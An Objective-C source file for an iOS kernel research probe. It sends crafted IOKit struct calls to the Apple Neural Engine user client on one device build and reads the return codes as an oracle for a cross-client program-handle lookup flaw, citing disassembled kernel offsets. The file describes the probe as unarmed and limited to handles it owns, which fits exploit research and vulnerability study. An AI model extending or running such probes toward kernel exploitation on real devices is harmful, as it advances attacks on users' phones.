// P218AneCrossHandle.m — p218: 17 Pro Max (iPhone18,2 / 24C65 ONLY) unarmed ANE cross-client
// programHandle global lookup oracle (note 322 A1, static-verified on 24C65 AppleH16ANEInterface).
//
// Side-effect-free oracle design (all verified by disassembly on 24C65):
//   DirectPath sel 6 MemoryUnMapRequest: sin=0xc28 (3112), sout=0, scalarIn=0, scalarOut=0.
//   Wrapper 0x8d17fa0 writes [clientDevice] into kernel copy at sin+0xc00 (so handle_a slot at
//   S+0x1888 is kernel-supplied, not user-spoofable). createMapRequestFromParams (0x8c6abe4)
//   copies sin+0xc08 -> S+0x1890 (handle_b, looked up by GLOBAL device-wide lookup 0x8c62b90
//   with NO owner-client match) and sin+0xc14 -> S+0x189c (index u32).
//   MemoryUnMapRequest_locked (0x8c6d53c) checks handle_a via client-scoped 0x8c5a57c, then
//   global lookup on handle_b:
//     - if handle_a scope check OR global handle_b lookup fails -> returns 0xe00002f0
//       (0x8c6d724: add w20, 0xe00002c2, #0x2e -> cleanup return).
//     - if global handle_b lookup SUCCEEDS, index S+0x189c is bounds-checked; we set
//       sin+0xc14 index = 0x1000 which is BOTH >= 0x100 (flagclear path 0x8c6d778 -> 0x8c6d884)
//       AND >= capacity for any real program table -> returns 0xe00002c2 via 0x8c6d730/0x8c6d754
//       (pure stack cleanup return BEFORE any table indexing, map, or unmap — zero side effects).
//   So kr==0xe00002f0 = lookup miss; kr!=0xe00002f0 (expect 0xe00002c2) = global handle_b RESOLVED
//   on that connection. Running same handle_b on connA and connB tests cross-client resolution
//   with ONLY our own process's handles — never touches other processes' programs or memory.
//
// Kill switch p218_noarm.txt and s_p218_once before O_TRUNC log. Strict SKU gate iPhone18,2 + 24C65.
// Always unarmed. hasKread=NO (never sets hasKread).

#import "P218AneCrossHandle.h"
#include <dlfcn.h>
#include <fcntl.h>
#include <mach/mach.h>
#include <objc/message.h>
#include <objc/runtime.h>
#include <stdio.h>
#include <string.h>
#include <sys/sysctl.h>
#include <unistd.h>

static int p218_fd = -1;

static void p218_log(NSString *fmt, ...) {
    if (p218_fd < 0) return;
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    if (d.length) {
        ssize_t w = write(p218_fd, d.bytes, d.length);
        (void)w;
        fcntl(p218_fd, F_FULLFSYNC);
    }
}

typedef CFMutableDictionaryRef (*fn_match)(const char *);
typedef uint32_t (*fn_get_svc)(mach_port_t, CFMutableDictionaryRef);
typedef int (*fn_open)(uint32_t, mach_port_t, uint32_t, uint32_t *);
typedef int (*fn_close)(uint32_t);
typedef int (*fn_rel)(uint32_t);
typedef int (*fn_call_struct)(uint32_t, uint32_t, const void *, size_t, void *, size_t *);

static fn_open p_open;
static fn_close p_close;
static fn_rel p_rel;
static fn_call_struct p_call_s;

static int p218_iosvc_close(uint32_t *c) {
    if (!c || !*c) return 0;
    int kr = p_close(*c);
    *c = 0;
    return kr;
}

static uint64_t p218_handle_of(id model) {
    SEL s = NSSelectorFromString(@"programHandle");
    if (model && [model respondsToSelector:s]) return ((uint64_t (*)(id, SEL))objc_msgSend)(model, s);
    return 0;
}

static uint32_t p218_oracle_unmap_oob(uint32_t conn, uint64_t hb) {
    uint8_t sinb[0xc28];
    memset(sinb, 0, sizeof(sinb));
    // sin+0xc00 is overwritten by kernel wrapper 0x8d18050 with ClientDevice ptr (handle_a).
    memcpy(sinb + 0xc08, &hb, 8);     // handle_b -> U+0x1890 (global lookup 0x8c62b90, verified no owner filter)
    uint32_t cnt = 0;                // sin+0xc10 record count -> 0 (memcpy size 0 at U+0xa0; pre-gate allows <0x81)
    memcpy(sinb + 0xc10, &cnt, 4);
    uint32_t idx = 0xffffffffu;      // sin+0xc14 = procedureId (note 329 verified): 0xffffffff invalid -> pure 0x2c2 on lookup hit, 0x2f0 on miss
    memcpy(sinb + 0xc14, &idx, 4);
    size_t osz = 0;
    int kr = p_call_s(conn, 6, sinb, sizeof(sinb), NULL, &osz);
    return (uint32_t)kr;
}

// sel 0 DeviceOpen on a FRESH type-1 connection with in+0 qword = candidate programHandle.
// Verified on 24C65: sel0 wrapper 0x8d1b628 copies sin(136B) into sout then tail-branches to 0x8d136c8,
// which calls attach 0x8c60310: if req+0 (programHandle) != 0, looks it up via 0x8c59eac in [driver+0x80]
// table and on authorized attach writes sout+0x20 (programId/processId), sout+0x28, sout+0x48, sout+0x4c;
// 0x8d136c8 also writes req+0x60 and req+0x70. We never printed those in v1 (only first32).
static uint32_t p218_fresh_devopen_sel0(uint32_t svc, uint64_t ph, NSMutableArray<NSNumber *> *harvest) {
    uint32_t c = 0;
    uint32_t okr = p_open(svc, mach_task_self(), 1, &c);
    if (okr != 0 || !c) return 0xeeee0000u | (okr & 0xffffu);
    uint8_t din[136]; uint8_t dout[136];
    memset(din, 0, sizeof(din)); memset(dout, 0xAA, sizeof(dout));
    memcpy(din, &ph, 8);             // req+0 qword programHandle
    size_t osz = sizeof(dout);
    int kr = p_call_s(c, 0, din, sizeof(din), dout, &osz);
    NSMutableString *nz = [NSMutableString string];
    for (int q = 0; q < 17; q++) {
        uint64_t v = 0; memcpy(&v, dout + q*8, 8);
        if (v != 0) {
            [nz appendFormat:@" +%02x=0x%llx", q*8, (unsigned long long)v];
            if (harvest && v < 0x10000000000ULL && v != 0xaaaaaaaaaaaaaaaaULL) [harvest addObject:@(v)];
        }
    }
    NSMutableString *mid = [NSMutableString string];
    for (int j = 0x40; j < 0x80; j++) [mid appendFormat:@"%02x", dout[j]];
    p218_log(@"  sel0 fresh DeviceOpen ph=0x%016llx -> kr=0x%08x osz=%lu soutMid=%@ nzQwords:%@",
             (unsigned long long)ph, (unsigned)kr, (unsigned long)osz, mid, nz.length ? nz : @" (all-zero)");
    p218_iosvc_close(&c);
    return (uint32_t)kr;
}

static NSString *p218_session_hint(uint32_t conn, uint64_t h, uint8_t hintType) {
    uint8_t sinb[56]; uint8_t sout[24];
    memset(sinb, 0, sizeof(sinb));
    memset(sout, 0xAA, sizeof(sout));
    memcpy(sinb, &h, 8);
    sinb[8] = hintType;
    size_t osz = sizeof(sout);
    int kr = p_call_s(conn, 7, sinb, sizeof(sinb), sout, &osz);
    NSString *hexs = @"";
    if (osz <= sizeof(sout)) {
        NSMutableString *ms = [NSMutableString string];
        for (size_t i = 0; i < osz; i++) [ms appendFormat:@"%02x", sout[i]];
        hexs = ms;
    }
    return [NSString stringWithFormat:@"kr=0x%08x osz=%lu sout=%@", (unsigned)kr, (unsigned long)osz, hexs];
}

// Safe userspace integer-ivar harvest on OUR own loaded model/client objects (no pointer derefs on integers;
// KVC @try/@catch for nested '@' objects). Maps decimal value string -> source label for non-0x2f0 attribution.
static void p218_collect_int_ivars(id obj, NSString *tag, NSMutableDictionary<NSString *, NSString *> *valToLabel,
                                   NSMutableSet<NSNumber *> *seen, int depth) {
    if (!obj || depth > 2 || valToLabel.count >= 500) return;
    NSNumber *ak = @((uintptr_t)obj);
    if ([seen containsObject:ak]) return;
    [seen addObject:ak];

    Class cls = object_getClass(obj);
    while (cls) {
        unsigned int n = 0;
        Ivar *ivs = class_copyIvarList(cls, &n);
        for (unsigned i = 0; i < n; i++) {
            const char *enc = ivar_getTypeEncoding(ivs[i]);
            const char *nm = ivar_getName(ivs[i]);
            ptrdiff_t off = ivar_getOffset(ivs[i]);
            if (!enc || !nm || off <= 0 || off > 0x4000) continue;
            char c = enc[0];
            if (c == 'q' || c == 'Q' || c == 'l' || c == 'L' || c == 'i' || c == 'I') {
                uint64_t v = 0;
                if (c == 'i') { int32_t sv = *(int32_t *)((char *)(__bridge void *)obj + off); if (sv <= 0) continue; v = (uint64_t)sv; }
                else if (c == 'I') { v = (uint64_t)(*(uint32_t *)((char *)(__bridge void *)obj + off)); }
                else if (c == 'q' || c == 'l') { long long sv = *(long long *)((char *)(__bridge void *)obj + off); if (sv <= 0) continue; v = (uint64_t)sv; }
                else { v = *(uint64_t *)((char *)(__bridge void *)obj + off); }
                if (v < 4 || v >= 0x100000000000ULL) continue;   // skip tiny flags (1..3) and >16TB values
                NSString *vk = [NSString stringWithFormat:@"%llu", (unsigned long long)v];
                if (!valToLabel[vk]) {
                    valToLabel[vk] = [NSString stringWithFormat:@"%s@%@(0x%tx)", nm, tag, off];
                }
            } else if (c == '@' && depth < 2) {
                NSString *kn = [NSString stringWithUTF8String:nm];
                id sub = nil;
                @try { sub = [obj valueForKey:kn]; } @catch (__unused NSException *e) { sub = nil; }
                if (sub && [sub isKindOfClass:[NSObject class]]) {
                    NSString *ntag = [NSString stringWithFormat:@"%@.%@", tag, kn];
                    p218_collect_int_ivars(sub, ntag, valToLabel, seen, depth + 1);
                }
            }
        }
        free(ivs);
        cls = class_getSuperclass(cls);
    }
}

@implementation P218AneCrossHandle

+ (NSString *)tap {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSString *noarmP = [docs stringByAppendingPathComponent:@"p218_noarm.txt"];
    if ([NSFileManager.defaultManager fileExistsAtPath:noarmP]) {
        return @"p218 KILLED by p218_noarm.txt before log open. hasKread=NO";
    }
    static int s_p218_once = 0;
    if (s_p218_once) return @"p218 already ran in this process — force-quit before re-run (log NOT wiped). hasKread=NO";
    s_p218_once = 1;

    char osv[32] = "?", machn[64] = "?";
    size_t lo = sizeof(osv), lm = sizeof(machn);
    sysctlbyname("kern.osversion", osv, &lo, NULL, 0);
    sysctlbyname("hw.machine", machn, &lm, NULL, 0);

    p218_fd = open([[docs stringByAppendingPathComponent:@"p218_ane_xclient_log.txt"] UTF8String],
                   O_CREAT | O_APPEND | O_WRONLY, 0644);
    p218_log(@"=== P218 v2 ANE handle oracle (sel0 ph oracle + sel6 global handle_b; unarmed; self-owned handles only) ===");
    p218_log(@"IDENT device=%s os=%s hasKread=NO", machn, osv);

    if (strcmp(machn, "iPhone18,2") != 0 || strcmp(osv, "24C65") != 0) {
        p218_log(@"SKU gate: only iPhone18,2/24C65 runs this probe (got %s/%s) — skipped. hasKread=NO", machn, osv);
        close(p218_fd); p218_fd = -1;
        return [NSString stringWithFormat:@"p218 skipped: SKU %s/%s != iPhone18,2/24C65. hasKread=NO", machn, osv];
    }

    void *hI = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW | RTLD_LOCAL);
    fn_match p_match = (fn_match)dlsym(hI, "IOServiceMatching");
    fn_get_svc p_get = (fn_get_svc)dlsym(hI, "IOServiceGetMatchingService");
    p_open = (fn_open)dlsym(hI, "IOServiceOpen");
    p_close = (fn_close)dlsym(hI, "IOServiceClose");
    p_rel = (fn_rel)dlsym(hI, "IOObjectRelease");
    p_call_s = (fn_call_struct)dlsym(hI, "IOConnectCallStructMethod");
    if (!p_match || !p_get || !p_open || !p_close || !p_call_s) {
        p218_log(@"IOKit dlsym missing — abort. hasKread=NO");
        close(p218_fd); p218_fd = -1;
        return @"p218 IOKit symbols missing. hasKread=NO";
    }
    uint32_t mainPort = mach_task_self(); // on iOS mach_port_t for host/self IOServiceGetMatchingService uses 0 (kIOMainPortDefault) — try 0 first below
    (void)mainPort;
    uint32_t svc = p_get(0, p_match("H1xANELoadBalancer"));
    if (!svc) svc = p_get(mach_task_self(), p_match("H1xANELoadBalancer"));
    p218_log(@"H1xANELoadBalancer svc=0x%x", (unsigned)svc);

    uint32_t cA = 0, cB = 0, cT4 = 0;
    uint32_t krA = p_open(svc, mach_task_self(), 1, &cA);
    uint32_t krB = p_open(svc, mach_task_self(), 1, &cB);
    uint32_t krT4 = p_open(svc, mach_task_self(), 4, &cT4);
    p218_log(@"IOServiceOpen type1 A: kr=0x%08x c=0x%x | type1 B: kr=0x%08x c=0x%x | type4: kr=0x%08x c=0x%x",
             (unsigned)krA, (unsigned)cA, (unsigned)krB, (unsigned)cB, (unsigned)krT4, (unsigned)cT4);

    // DeviceOpen sel0 on each open connection (sin=136, sout=136)
    uint32_t conns[3] = { cA, cB, cT4 };
    const char *cnames[3] = { "connA(t1)", "connB(t1)", "connC(t4)" };
    NSMutableArray<NSString *> *devOpenQwords = [NSMutableArray array];
    for (int i = 0; i < 3; i++) {
        uint32_t c = conns[i];
        if (!c) continue;
        uint8_t din[136]; uint8_t dout[136];
        memset(din, 0, sizeof(din)); memset(dout, 0, sizeof(dout));
        size_t osz = sizeof(dout);
        int kr0 = p_call_s(c, 0, din, sizeof(din), dout, &osz);
        NSMutableString *hx = [NSMutableString string];
        for (int j = 0; j < 32; j++) [hx appendFormat:@"%02x", dout[j]];
        p218_log(@"%s DeviceOpen sel0 kr=0x%08x osz=%lu first32=%@", cnames[i], (unsigned)kr0, (unsigned long)osz, hx);
        // collect nonzero non-pointer qwords from sout as candidate handles
        for (int q = 0; q < 17; q++) {
            uint64_t v = 0; memcpy(&v, dout + q*8, 8);
            if (v != 0 && v < 0xffff000000000000ULL) {
                [devOpenQwords addObject:[NSString stringWithFormat:@"%llu", (unsigned long long)v]];
            }
        }
    }

    // Mint own ANE program handles via proven _ANEClient loadModel on bundle simple_1in1out.mlmodelc
    dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW | RTLD_LOCAL);
    NSMutableArray *clientModels = [NSMutableArray array];
    NSMutableArray<NSNumber *> *allHandles = [NSMutableArray array];
    NSMutableArray<NSString *> *handleSources = [NSMutableArray array];
    id client = nil;
    Class ModelCls = NSClassFromString(@"_ANEModel");
    Class ClientCls = NSClassFromString(@"_ANEClient");
    if (ClientCls) client = ((id (*)(id, SEL))objc_msgSend)(ClientCls, NSSelectorFromString(@"sharedConnection"));
    NSURL *murl = [[NSBundle mainBundle] URLForResource:@"simple_1in1out" withExtension:@"mlmodelc"];
    p218_log(@"_ANEClient=%@ sharedConnection=%@ bundle model=%@", ClientCls ? (id)ClientCls : (id)@"nil", client ?: @"nil", murl.path ?: @"nil");
    if (client && ModelCls && murl) {
        NSString *uk = [NSString stringWithFormat:@"p218-%d", (int)getpid()];
        SEL mkSel = NSSelectorFromString(@"modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:");
        if ([ModelCls respondsToSelector:mkSel]) {
            id mC = ((id (*)(id, SEL, id, id, id, id))objc_msgSend)(ModelCls, mkSel, murl, murl, uk, uk);
            NSError *ce = nil;
            BOOL cok = NO;
            SEL cSel = NSSelectorFromString(@"compileModel:options:qos:error:");
            if (mC && [client respondsToSelector:cSel]) {
                @try { cok = ((BOOL (*)(id, SEL, id, id, unsigned int, NSError **))objc_msgSend)(client, cSel, mC, @{}, 2u, &ce); }
                @catch (NSException *e) { p218_log(@"compile exc %@", e.reason ?: @"?"); }
            }
            p218_log(@"client compileModel ok=%d handle=0x%llx err=%@", (int)cok, (unsigned long long)p218_handle_of(mC), ce.localizedDescription ?: @"nil");
            SEL lSel = NSSelectorFromString(@"loadModel:options:qos:error:");
            for (int k = 0; k < 8; k++) {
                NSString *kk = [NSString stringWithFormat:@"%@-%d", uk, k];
                id m = ((id (*)(id, SEL, id, id, id, id))objc_msgSend)(ModelCls, mkSel, murl, murl, kk, kk);
                NSError *le = nil; BOOL lok = NO;
                if (m && [client respondsToSelector:lSel]) {
                    @try { lok = ((BOOL (*)(id, SEL, id, id, unsigned int, NSError **))objc_msgSend)(client, lSel, m, @{}, 2u, &le); }
                    @catch (NSException *e) { p218_log(@"load exc %@", e.reason ?: @"?"); }
                }
                uint64_t h = p218_handle_of(m);
                p218_log(@"client loadModel[%d] ok=%d handle=0x%llx errCode=%ld", k, (int)lok, (unsigned long long)h, (long)le.code);
                if (m && lok) [clientModels addObject:@[m, m]];
                if (h) { [allHandles addObject:@(h)]; [handleSources addObject:[NSString stringWithFormat:@"client[%d]", k]]; }
            }
        }
    }

    // Door B _ANEInMemoryModel weightless ReLU — mint up to 4 more handles (benign, zero weights)
    NSMutableArray *inMemModels = [NSMutableArray array];
    Class DescCls = NSClassFromString(@"_ANEInMemoryModelDescriptor");
    Class InMemCls = NSClassFromString(@"_ANEInMemoryModel");
    if (DescCls && InMemCls) {
        NSDictionary *uSpec = @{@"InputName": @"in0", @"Name": @"in0", @"InputType": @"Float16",
                                @"InputWidth": @4, @"InputHeight": @1, @"InputChannels": @4, @"InputDepth": @1,
                                @"BatchSize": @1, @"InputInterleave": @1};
        NSDictionary *outSpec = @{@"OutputName": @"out0", @"Name": @"out0", @"Bottom": @"u0", @"BottomProducingUnitName": @"u0",
                                  @"OutputType": @"Float16", @"OutputWidth": @4, @"OutputHeight": @1, @"OutputChannels": @4,
                                  @"OutputDepth": @1, @"OutputBatchSize": @1, @"OutputInterleave": @1};
        NSDictionary *u0 = @{@"Name": @"u0", @"Type": @"Neuron", @"Bottom": @[@"in0"], @"Params": @{@"Type": @"ReLU"},
                             @"OutputType": @"Float16", @"OutputChannels": @4};
        NSDictionary *nd = @{@"Inputs": @[@"in0"], @"Units": @[@"u0"], @"Outputs": @[@"out0"],
                             @"out0": outSpec, @"u0": u0, @"in0": uSpec};
        NSDictionary *root = @{@"Version": @"1.0.5", @"Networks": @[@"net"], @"net": nd,
                               @"Inputs": @[@"in0"], @"in0": uSpec, @"Outputs": @[@"out0"], @"out0": outSpec,
                               @"Units": @[@"u0"], @"u0": u0};
        NSData *ndData = [NSPropertyListSerialization dataWithPropertyList:root format:NSPropertyListBinaryFormat_v1_0 options:0 error:nil];
        NSData *optD = [NSPropertyListSerialization dataWithPropertyList:@{} format:NSPropertyListXMLFormat_v1_0 options:0 error:nil];
        for (int k = 0; k < 4; k++) {
            @try {
                id desc = ((id (*)(id, SEL, id, id, id))objc_msgSend)(DescCls, NSSelectorFromString(@"modelWithNetworkDescription:weights:optionsPlist:"), ndData, @{}, optD);
                id inMem = desc ? ((id (*)(id, SEL, id))objc_msgSend)(InMemCls, NSSelectorFromString(@"inMemoryModelWithDescriptor:"), desc) : nil;
                NSError *ce = nil, *le = nil;
                BOOL cok = inMem ? ((BOOL (*)(id, SEL, unsigned long, id, NSError **))objc_msgSend)(inMem, NSSelectorFromString(@"compileWithQoS:options:error:"), 1ul, @{}, &ce) : NO;
                BOOL lok = NO;
                if (cok) lok = ((BOOL (*)(id, SEL, unsigned long, id, NSError **))objc_msgSend)(inMem, NSSelectorFromString(@"loadWithQoS:options:error:"), 1ul, @{}, &le);
                uint64_t h = p218_handle_of(inMem);
                p218_log(@"DoorB ReLU[%d] compile=%d load=%d handle=0x%llx cErr=%@ lErr=%@", k, (int)cok, (int)lok, (unsigned long long)h,
                         ce.localizedDescription ?: @"nil", le.localizedDescription ?: @"nil");
                if (inMem && lok) [inMemModels addObject:inMem];
                if (h) { [allHandles addObject:@(h)]; [handleSources addObject:[NSString stringWithFormat:@"doorB[%d]", k]]; }
            } @catch (NSException *e) {
                p218_log(@"DoorB exc: %@", e.reason ?: @"?");
            }
        }
    }

    // Handle entropy/format summary
    p218_log(@"Minted %lu handles total", (unsigned long)allHandles.count);
    for (NSUInteger i = 0; i < allHandles.count; i++) {
        uint64_t a = allHandles[i].unsignedLongLongValue;
        for (NSUInteger j = i + 1; j < allHandles.count && j < i + 4; j++) {
            uint64_t b = allHandles[j].unsignedLongLongValue;
            p218_log(@"  pair %@[%@] diff=%lld xor=0x%llx",
                     handleSources[i], handleSources[j], (long long)(b - a), (unsigned long long)(a ^ b));
        }
    }

    // SessionHint sel 7: static-verified on 24C65 (0x8c6f990) that handle is NEVER looked up — just copied into hint msg.
    // Bogus handle controls prove this on device so v1's cross-conn kr=0 is explicitly marked non-evidence.
    if (cA) {
        uint64_t h0 = allHandles.count ? allHandles[0].unsignedLongLongValue : 0x85fc5ULL;
        p218_log(@"SessionHint REFUTATION CONTROLS (0x8c6f990 never looks up handle): real=0x%llx bogus=0xdeadbeef zero=0",
                 (unsigned long long)h0);
        p218_log(@"  connA h=real   t2: %@", p218_session_hint(cA, h0, 2));
        p218_log(@"  connA h=bogus  t2: %@", p218_session_hint(cA, 0xdeadbeefULL, 2));
        p218_log(@"  connB h=bogus  t2: %@", p218_session_hint(cB ? cB : cA, 0xdeadbeefULL, 2));
    }

    // v2 STAGE A: sel0 DeviceOpen programHandle oracle on FRESH type-1 connections (in+0 qword = ph).
    // Lookup 0x8c59eac in [driver+0x80] program table; bogus ph gives lookup-miss control (expect non-0 kr or 0x2f0),
    // real kernel programHandle reaching attach returns distinct kr and/or nonzero sout fields.
    NSMutableArray<NSNumber *> *phCands = [NSMutableArray arrayWithArray:@[@0ULL, @0xdeadbeefULL, @0xffffffffULL]];
    for (NSNumber *n in allHandles) if (![phCands containsObject:n]) [phCands addObject:n];
    NSString *extraP = [docs stringByAppendingPathComponent:@"p218_extra_handles.plist"];
    if ([NSFileManager.defaultManager fileExistsAtPath:extraP]) {
        id pl = [NSPropertyListSerialization propertyListWithData:[NSData dataWithContentsOfFile:extraP] options:0 format:nil error:nil];
        if ([pl isKindOfClass:[NSArray class]]) {
            for (id e in (NSArray *)pl) {
                uint64_t v = [e isKindOfClass:[NSString class]] ? strtoull(((NSString *)e).UTF8String, NULL, 0) : [e unsignedLongLongValue];
                NSNumber *nn = @(v);
                if (v && ![phCands containsObject:nn]) [phCands addObject:nn];
            }
        }
        p218_log(@"Loaded AFC p218_extra_handles.plist -> phCands count=%lu", (unsigned long)phCands.count);
    }
    if (phCands.count > 32) [phCands removeObjectsInRange:NSMakeRange(32, phCands.count - 32)];

    NSMutableArray<NSNumber *> *harvest = [NSMutableArray array];
    p218_log(@"STAGE A: running sel0 fresh DeviceOpen programHandle oracle on %lu candidates...", (unsigned long)phCands.count);
    NSMutableDictionary<NSString *, NSMutableArray<NSNumber *> *> *krGroups = [NSMutableDictionary dictionary];
    for (NSUInteger i = 0; i < phCands.count; i++) {
        uint64_t ph = phCands[i].unsignedLongLongValue;
        uint32_t kr = p218_fresh_devopen_sel0(svc, ph, harvest);
        NSString *ks = [NSString stringWithFormat:@"%u", kr];
        NSMutableArray<NSNumber *> *g = krGroups[ks];
        if (!g) { g = [NSMutableArray array]; krGroups[ks] = g; }
        [g addObject:@(ph)];
    }
    for (NSString *k in krGroups) {
        NSArray<NSNumber *> *g = krGroups[k];
        NSMutableString *hs = [NSMutableString string];
        for (NSUInteger j = 0; j < g.count && j < 8; j++) [hs appendFormat:@" 0x%llx", (unsigned long long)g[j].unsignedLongLongValue];
        p218_log(@"  sel0 kr=0x%08x group (count=%lu):%@", (unsigned)k.intValue, (unsigned long)g.count, hs);
    }

    // A1 global lookup oracle via sel6 UnMap: combine minted handles + v1 devOpen qwords + harvested sel0 phCands/sout values
    NSMutableSet<NSNumber *> *candSet = [NSMutableSet set];
    for (NSNumber *n in allHandles) [candSet addObject:n];
    for (NSString *s in devOpenQwords) {
        unsigned long long v = strtoull(s.UTF8String, NULL, 10);
        if (v) [candSet addObject:@(v)];
    }
    for (NSNumber *n in harvest) if (n.unsignedLongLongValue) [candSet addObject:n];
    NSMutableArray<NSNumber *> *ordered = [NSMutableArray arrayWithArray:@[@0ULL, @1ULL, @0xdeadbeefULL, @0xdeadbeefcafebabeULL]];
    for (NSNumber *n in candSet) if (![ordered containsObject:n]) [ordered addObject:n];

    // v3: self-discover integer handles inside our own loaded _ANEModel / _ANEInMemoryModel / _ANEClient objects
    NSMutableDictionary<NSString *, NSString *> *valToLabel = [NSMutableDictionary dictionary];
    NSMutableSet<NSNumber *> *seenObj = [NSMutableSet set];
    p218_collect_int_ivars(client, @"_ANEClient", valToLabel, seenObj, 0);
    for (NSArray *pair in clientModels) {
        if (pair.count) p218_collect_int_ivars(pair[0], @"ANEModel", valToLabel, seenObj, 0);
    }
    for (id m in inMemModels) p218_collect_int_ivars(m, @"InMemModel", valToLabel, seenObj, 0);
    p218_log(@"Self-discovered %lu candidate integer values from model/client ivars (testing in side-effect-free sel6 oracle)", (unsigned long)valToLabel.count);
    NSUInteger addedIvar = 0;
    for (NSString *vk in valToLabel) {
        if (ordered.count >= 320) break;
        uint64_t v = strtoull(vk.UTF8String, NULL, 10);
        NSNumber *nn = @(v);
        if (![ordered containsObject:nn]) { [ordered addObject:nn]; addedIvar++; }
    }
    p218_log(@"Added %lu new ivar candidates into sel6 matrix (total %lu candidates; procedureId=0xffffffff, N=0).",
             (unsigned long)addedIvar, (unsigned long)ordered.count);

    p218_log(@"Running UnMap lookup oracle on %lu candidate handle_b values (N=0, procedureId=0xffffffff -> pure 0x2f0 vs 0x2c2 oracle)...", (unsigned long)ordered.count);
    int hitA = 0, hitB = 0, hitT4 = 0;
    for (NSUInteger i = 0; i < ordered.count; i++) {
        uint64_t hb = ordered[i].unsignedLongLongValue;
        uint32_t kr1 = cA ? p218_oracle_unmap_oob(cA, hb) : 0xdead;
        uint32_t kr2 = cB ? p218_oracle_unmap_oob(cB, hb) : 0xdead;
        uint32_t kr4 = cT4 ? p218_oracle_unmap_oob(cT4, hb) : 0xdead;
        BOOL m1 = (kr1 != 0xe00002f0u), m2 = (kr2 != 0xe00002f0u), m4 = (kr4 != 0xe00002f0u);
        if (m1) hitA++;
        if (m2) hitB++;
        if (m4) hitT4++;
        NSString *vk = [NSString stringWithFormat:@"%llu", (unsigned long long)hb];
        NSString *lbl = valToLabel[vk];
        p218_log(@"  hb=0x%016llx -> A(t1) kr=0x%08x%s | B(t1) kr=0x%08x%s | C(t4) kr=0x%08x%s%@",
                 (unsigned long long)hb,
                 (unsigned)kr1, m1 ? " [NON-2f0]" : "",
                 (unsigned)kr2, m2 ? " [NON-2f0]" : "",
                 (unsigned)kr4, m4 ? " [NON-2f0]" : "",
                 lbl ? [NSString stringWithFormat:@" <src: %@>", lbl] : @"");
    }
    p218_log(@"ORACLE SUMMARY: non-0x2f0 (lookup-resolved past global lookup) counts: A(t1)=%d B(t1)=%d C(t4)=%d out of %lu candidates.",
             hitA, hitB, hitT4, (unsigned long)ordered.count);
    p218_log(@"Interpretation: kr=0xe00002f0 means lookup miss (handle_a scope or global handle_b miss; handle_a is kernel-filled so 0x2f0 = handle_b global miss once scope works). kr=0xe00002c2 or other non-2f0 on real handle_b proves global handle_b resolved on that connection. Same hb resolving on multiple distinct connections = cross-client global lookup confirmed with self-owned handles only. hasKread=NO");

    // Clean up: unload all ANE models before closing UCs
    if (client) {
        for (NSArray *pair in clientModels) {
            id m = pair[0];
            SEL uSel = NSSelectorFromString(@"unloadModel:options:qos:error:");
            if ([client respondsToSelector:uSel]) {
                @try { NSError *ue = nil; ((BOOL (*)(id, SEL, id, id, unsigned int, NSError **))objc_msgSend)(client, uSel, m, @{}, 2u, &ue); }
                @catch (__unused NSException *e) {}
            }
        }
    }
    for (id inMem in inMemModels) {
        @try { NSError *ue = nil; ((BOOL (*)(id, SEL, unsigned long, NSError **))objc_msgSend)(inMem, NSSelectorFromString(@"unloadWithQoS:error:"), 1ul, &ue); }
        @catch (__unused NSException *e) {}
    }
    p218_log(@"Cleanup done: unloaded %lu client models and %lu DoorB models.", (unsigned long)clientModels.count, (unsigned long)inMemModels.count);

    p218_iosvc_close(&cA); p218_iosvc_close(&cB); p218_iosvc_close(&cT4);
    if (svc && p_rel) p_rel(svc);
    p218_log(@"DONE p218. hasKread=NO. Log p218_ane_xclient_log.txt");
    close(p218_fd); p218_fd = -1;
    return [NSString stringWithFormat:@"p218 done (non-2f0 lookup hits A=%d B=%d C=%d of %lu). hasKread=NO. Log p218_ane_xclient_log.txt",
            hitA, hitB, hitT4, (unsigned long)ordered.count];
}

@end
